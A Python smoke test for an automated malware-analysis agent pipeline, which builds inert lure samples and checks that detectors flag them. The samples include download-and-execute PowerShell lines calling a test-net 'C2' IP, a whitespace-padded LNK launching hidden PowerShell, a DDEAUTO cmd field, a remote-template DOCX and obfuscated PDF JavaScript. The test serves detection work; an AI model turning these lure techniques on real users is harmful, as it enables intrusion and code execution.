"""
End-to-end smoke test for the File / Malware Analysis Father Agent.

Builds a synthetic staging folder of INERT test samples (no real malware:
TEST-NET IPs from RFC 5737, copies of Windows' own signed binaries, and
hand-crafted lure *formats* that contain no working payload), runs the whole
File_Analysis_Father_Agent tree in AUTOMATIC mode, and checks that every
stage produced what it should.

    python tests/smoke_file_analysis.py              # LLM calls stubbed (deterministic, offline)
    python tests/smoke_file_analysis.py --live-llm   # use the configured LLM provider
    python tests/smoke_file_analysis.py --keep       # keep the staging folder for inspection

Exit code 0 = all checks passed.
"""
import argparse
import asyncio
import base64
import csv
import json
import os
import shutil
import struct
import sys
import tempfile
import zipfile
import zlib
from datetime import datetime
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO_ROOT))

SYS32 = Path(os.environ.get("SystemRoot", r"C:\Windows")) / "System32"
C2_IP = "198.51.100.7"          # RFC 5737 TEST-NET-2, never routable
TEMPLATE_URL = "http://198.51.100.9/t.dotm"


# ---------------------------------------------------------------------------
# Sample builders (all inert)
# ---------------------------------------------------------------------------

def build_lnk(target_rel: str, args: str, icon: str, machine_id: str) -> bytes:
    """Minimal [MS-SHLLINK]: header + StringData (relative path, args, icon)
    + TrackerDataBlock. Flags: HasRelativePath|HasArguments|HasIconLocation|IsUnicode."""
    flags = 0x08 | 0x20 | 0x40 | 0x80
    header = struct.pack("<I16sII8s8s8sIiIHHII",
                         0x4C, bytes.fromhex("0114020000000000c000000000000046"), flags, 0x20,
                         b"\0" * 8, b"\0" * 8, b"\0" * 8, 0, 0, 7, 0, 0, 0, 0)
    assert len(header) == 0x4C

    def sd(s: str) -> bytes:
        return struct.pack("<H", len(s)) + s.encode("utf-16le")

    tracker = struct.pack("<IIII", 0x60, 0xA0000003, 0x58, 0) + machine_id.encode("ascii").ljust(16, b"\0") + b"\0" * 64
    return header + sd(target_rel) + sd(args) + sd(icon) + tracker + struct.pack("<I", 0)


def build_pdf() -> bytes:
    hidden_js = zlib.compress(b"app.launchURL('http://198.51.100.8/x', true); eval(unescape('%u4141%u4141'));")
    body = (
        b"%PDF-1.7\n"
        b"1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >> endobj\n"
        b"2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n"
        b"3 0 obj << /Type /Page /Parent 2 0 R /Annots [5 0 R] >> endobj\n"
        # '/#4A#61vaScript' == '/JavaScript' (pdfid's name-obfuscation tell)
        b"4 0 obj << /Type /Action /S /#4A#61vaScript /JS (app.alert\\('smoke test'\\); this.exportDataObject\\({cName: 'a', nLaunch: 2}\\);) >> endobj\n"
        b"5 0 obj << /Type /Annot /Subtype /Link /A << /S /URI /URI (http://198.51.100.8/login) >> >> endobj\n"
        b"6 0 obj << /Length " + str(len(hidden_js)).encode() + b" /Filter /FlateDecode >>\nstream\n" + hidden_js + b"\nendstream\nendobj\n"
        b"trailer << /Root 1 0 R >>\n%%EOF\n"
    )
    return body


def build_docx(path: Path) -> None:
    with zipfile.ZipFile(path, "w") as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("word/document.xml",
                   '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r>'
                   '<w:instrText>DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k whoami"</w:instrText></w:r></w:p></w:body></w:document>')
        z.writestr("word/_rels/settings.xml.rels",
                   '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                   '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                   f'Target="{TEMPLATE_URL}" TargetMode="External"/></Relationships>')


RTF = (b"{\\rtf1{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}\\objdata "
       b"01050000020000000b0000004571756174696f6e2e3300000000000000000000}}")


def build_ps1() -> str:
    inner = f"IEX (New-Object Net.WebClient).DownloadString('http://{C2_IP}/stage2.ps1')"
    enc = base64.b64encode(inner.encode("utf-16le")).decode()
    return ('$p = ("{1}{0}" -f \'Shell\',\'Power\')\n'
            f"powershell.exe -nop -w hidden -enc {enc}\n")


VBS_UTF16_NO_BOM = ('Set s = CreateObject(Chr(87) & Chr(83) & "cript.Shell")\r\n'
                    's.Run Chr(99) & Chr(109) & Chr(100) & " /c whoami", 0\r\n').encode("utf-16le")


def build_staging(root: Path) -> dict:
    """Returns {label: relative_path} for the checks."""
    cat = lambda c: (root / c / "raw").mkdir(parents=True, exist_ok=True) or (root / c / "raw")
    downloads, temp, pdl, shortcuts = cat("Downloads"), cat("TempFolder"), cat("ProgramDataList"), cat("Shortcuts")
    files = {}

    shutil.copy2(SYS32 / "notepad.exe", downloads / "invoice.pdf.exe")                 # double extension
    files["double_ext_pe"] = r"Downloads\raw\invoice.pdf.exe"
    shutil.copy2(SYS32 / "notepad.exe", temp / "notepad_copy.exe")                      # duplicate -> dedupe
    shutil.copy2(SYS32 / "cmd.exe", pdl / "svchost.exe")                                # masquerade + handoff
    files["masq_pe"] = r"ProgramDataList\raw\svchost.exe"
    (downloads / "update.ps1").write_text(build_ps1(), encoding="utf-8")
    files["ps1"] = r"Downloads\raw\update.ps1"
    (temp / "update.vbs").write_bytes(VBS_UTF16_NO_BOM)                                 # UTF-16LE, no BOM
    files["vbs_utf16"] = r"TempFolder\raw\update.vbs"
    (downloads / "statement.pdf").write_bytes(build_pdf())
    files["pdf"] = r"Downloads\raw\statement.pdf"
    build_docx(downloads / "contract.docx")
    files["docx"] = r"Downloads\raw\contract.docx"
    (downloads / "report.doc").write_bytes(RTF)                                         # RTF named .doc
    files["rtf"] = r"Downloads\raw\report.doc"
    lnk = build_lnk(r"..\..\..\Windows\System32\cmd.exe",
                    " " * 120 + f"/c powershell -nop -w hidden IEX (iwr http://{C2_IP}/a.ps1)",
                    r"%SystemRoot%\System32\imageres.dll", "LURE-BUILDER")
    (shortcuts / "Invoice.pdf.lnk").write_bytes(lnk)
    files["lnk"] = r"Shortcuts\raw\Invoice.pdf.lnk"
    with zipfile.ZipFile(downloads / "invoice_lure.zip", "w") as z:                    # LNK + DLL lure
        z.writestr("Invoice.lnk", lnk)
        z.write(SYS32 / "version.dll", "helper.dll")
    files["zip"] = r"Downloads\raw\invoice_lure.zip"
    (downloads / "notes.txt").write_text("Quarterly planning notes. Nothing to see here.\n", encoding="utf-8")
    files["clean_txt"] = r"Downloads\raw\notes.txt"

    with open(root / "hash_manifest.csv", "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=["timestamp", "category", "source_path", "dest_path", "algorithm",
                                          "source_hash", "dest_hash", "size_bytes", "verified", "error"])
        w.writeheader()
        w.writerow({"category": "ProgramDataList", "source_path": r"C:\Users\Public\svchost.exe",
                    "dest_path": str(pdl / "svchost.exe")})
        w.writerow({"category": "Downloads", "source_path": r"C:\Users\victim\Downloads\invoice.pdf.exe",
                    "dest_path": str(downloads / "invoice.pdf.exe")})
    (root / "handoffs.json").write_text(json.dumps([{
        "source_agent": "Autoruns_Analyzer", "original_path": r"C:\Users\Public\svchost.exe",
        "staged_path": str(pdl / "svchost.exe"), "reason": "smoke test"}]), encoding="utf-8")
    return files


def write_yara_rules(folder: Path) -> None:
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "smoke.yar").write_text(
        'rule Smoke_Test_C2_IP { meta: description = "smoke-test C2 IP" severity = "High" '
        f'strings: $a = "{C2_IP}" ascii wide nocase condition: $a }}\n', encoding="utf-8")


# ---------------------------------------------------------------------------
# Run + checks
# ---------------------------------------------------------------------------

def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--live-llm", action="store_true")
    ap.add_argument("--keep", action="store_true")
    args = ap.parse_args()

    work = Path(tempfile.mkdtemp(prefix="iai_smoke_"))
    staging = work / f"investigation_staging_{datetime.now():%Y%m%d_%H%M%S}"
    staging.mkdir()
    files = build_staging(staging)
    write_yara_rules(work / "yara_rules")
    os.environ["YARA_RULES_DIR"] = str(work / "yara_rules")

    from bridge.hitl_bridge import bridge
    bridge.execution_mode = "AUTOMATIC"  # auto-approve every HITL step
    if not args.live_llm:
        from core.base_agent import BaseHITLAgent

        async def _stub(self, data_context):
            return {"agent_name": self.agent_name, "status": "Clean", "anomalies_found": [],
                    "summary": "LLM stubbed by smoke test"}
        BaseHITLAgent.execute_llm_analysis = _stub

    from agents.orchestrators.file_analysis_master import FileAnalysisMaster
    from core.handoff import iter_anomalies

    print(f"[*] staging: {staging}")
    report = asyncio.run(FileAnalysisMaster().execute_investigation(staging_dir=str(staging)))

    failures = []

    def check(cond, msg):
        print(("  [PASS] " if cond else "  [FAIL] ") + msg)
        if not cond:
            failures.append(msg)

    by_rel = lambda items: {i["filepath"]: i for i in items}
    verdicts = by_rel(report["file_verdicts"])
    manifest = json.loads((staging / "File_Intake_Manifest.json").read_text(encoding="utf-8"))
    recs = {r["relative_path"]: r for r in manifest["records"]}

    print("\n[*] Pipeline")
    check((staging / "File_Analysis_Master_Report.json").is_file(), "File_Analysis_Master_Report.json written")
    check((staging / "Binary_Analysis_Report.json").is_file(), "Binary_Analysis_Report.json written")
    check((staging / "Document_Script_Analysis_Report.json").is_file(), "Document_Script_Analysis_Report.json written")
    check(not report["sub_agent_errors"], f"no sub-agent errors {report['sub_agent_errors'] or ''}")
    tree_count = sum(1 for _ in iter_anomalies(report))
    check(tree_count == report["total_anomalies_flagged"],
          f"no double counting in report tree (iter_anomalies={tree_count}, total={report['total_anomalies_flagged']})")

    print("\n[*] Intake")
    fams = manifest["by_family"]
    for fam in ("pe", "script", "pdf", "office_ooxml", "rtf", "archive", "lnk"):
        check(fams.get(fam, 0) > 0, f"family '{fam}' routed ({fams.get(fam, 0)})")
    check(manifest["extracted_from_containers"] >= 2, f"ZIP members extracted ({manifest['extracted_from_containers']})")
    check(recs.get(files["vbs_utf16"], {}).get("type_family") == "script", "BOM-less UTF-16LE .vbs typed as script")
    check(any(r.get("duplicate_of") for r in manifest["records"]), "duplicate notepad copy de-duplicated")
    check(recs.get(files["masq_pe"], {}).get("handoff_source_agent") == "Autoruns_Analyzer", "handoff provenance recorded")
    check(any(i["type"] == "Double File Extension" for i in recs.get(files["double_ext_pe"], {}).get("indicators", [])),
          "double extension flagged")
    check(recs.get(files["rtf"], {}).get("type_family") == "rtf", "RTF-named-.doc typed by content")

    print("\n[*] Analyzers")
    static = by_rel([s for s in report["static_reports"]])
    masq = static.get(files["masq_pe"], {})
    check(any(i["type"] in ("system_binary_name_mismatch", "system_binary_wrong_location") for i in masq.get("indicators", [])),
          "svchost.exe masquerade detected by static triage")
    check(bool(report["capabilities_by_file"]), "capability mapper produced mappings (capa or heuristic)")
    ps1 = by_rel(report["script_reports"]).get(files["ps1"], {})
    check(any("DownloadString" in l["output_excerpt"] for l in ps1.get("deobfuscation_layers", [])), "PowerShell -enc layer decoded")
    vbs = by_rel(report["script_reports"]).get(files["vbs_utf16"], {})
    check(any("WScript.Shell" in l["output_excerpt"] or "WS" in l["output_excerpt"] for l in vbs.get("deobfuscation_layers", [])),
          "VBScript Chr() chain rebuilt")
    docx = by_rel(report["office_reports"]).get(files["docx"], {})
    check(any(r["type"] == "attachedTemplate" for r in docx.get("external_relationships", [])), "remote template injection found")
    check(bool(docx.get("dde_links")), "DDEAUTO field found")
    rtf = by_rel(report["office_reports"]).get(files["rtf"], {})
    check(any(b["keyword"] == "Equation Editor object" for b in rtf.get("behaviors", [])), "RTF Equation Editor object found")
    pdf = by_rel(report["pdf_reports"]).get(files["pdf"], {})
    check(bool(pdf.get("javascript_snippets")) and pdf.get("obfuscated_names", 0) > 0, "PDF JavaScript + #xx name obfuscation found")
    check(pdf.get("streams_decoded", 0) >= 1, "PDF FlateDecode stream inflated")
    lnk = by_rel(report["shortcut_reports"]).get(files["lnk"], {})
    check("powershell" in (lnk.get("arguments") or "") and lnk.get("machine_id") == "LURE-BUILDER", "LNK args + MachineID parsed")
    check(any(b["keyword"] == "Whitespace-padded LNK arguments" for b in lnk.get("behaviors", [])), "LNK whitespace padding flagged")
    zipr = by_rel(report["container_reports"]).get(files["zip"], {})
    check(any(b["keyword"] == "LNK + payload lure layout" for b in zipr.get("behaviors", [])), "ZIP LNK+DLL lure layout flagged")

    print("\n[*] Verdicts")
    for label in ("double_ext_pe", "masq_pe", "ps1", "vbs_utf16", "pdf", "docx", "rtf", "lnk", "zip"):
        v = verdicts.get(files[label])
        check(v is not None and v["verdict"] != "Clean", f"{label:14s} -> {v['verdict'] if v else 'MISSING'} ({v['score'] if v else '-'})")
    txt = verdicts.get(files["clean_txt"])
    check(txt is None or txt["verdict"] == "Clean", f"clean text stays Clean ({txt['verdict'] if txt else 'not scored'})")
    ioc_csv = (staging / "File_Analysis_IOCs.csv")
    check(ioc_csv.is_file() and C2_IP in ioc_csv.read_text(encoding="utf-8"), "IOC CSV contains the C2 IP")
    try:
        import yara  # noqa: F401
        check(any(a.get("anomaly_type", "").startswith("YARA Match: Smoke_Test_C2_IP")
                  for a in next((d for d in report["detailed_agent_reports"] if d.get("agent_name") == "YARA_Signature_Scanner"), {})
                  .get("ai_analysis", {}).get("anomalies_found", [])), "YARA rule-pack match")
    except ImportError:
        print("  [SKIP] yara-python not installed")

    print("\n[*] Verdict table")
    for v in report["file_verdicts"]:
        print(f"  {v['verdict']:10s} {v['score']:3d}  {v['filepath']}")

    print(f"\n{'ALL CHECKS PASSED' if not failures else f'{len(failures)} CHECK(S) FAILED'}")
    if args.keep or failures:
        print(f"[*] staging kept for inspection: {staging}")
    else:
        shutil.rmtree(work, ignore_errors=True)
    return 0 if not failures else 1


if __name__ == "__main__":
    sys.exit(main())
